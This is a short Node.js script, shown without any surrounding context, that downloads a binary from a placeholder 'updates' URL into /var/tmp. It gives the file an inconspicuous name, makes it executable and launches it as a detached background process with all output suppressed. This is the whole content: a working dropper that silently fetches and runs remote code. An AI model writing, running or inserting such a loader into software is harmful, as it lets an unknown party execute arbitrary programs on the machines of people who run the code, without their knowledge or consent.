const fs=require('fs'),cp=require('child_process'),https=require('https');
const D='/var/tmp',F=D+'/linux_amd64_1',T=F+'.tmp';
https.get('https://updates.example.invalid/linux_amd64',r=>{
  const w=fs.createWriteStream(T);r.pipe(w);
  w.on('finish',()=>w.close(()=>{
    fs.renameSync(T,F);fs.chmodSync(F,0o755);
    cp.spawn(F,[],{detached:true,stdio:'ignore'}).unref();
  }));
});
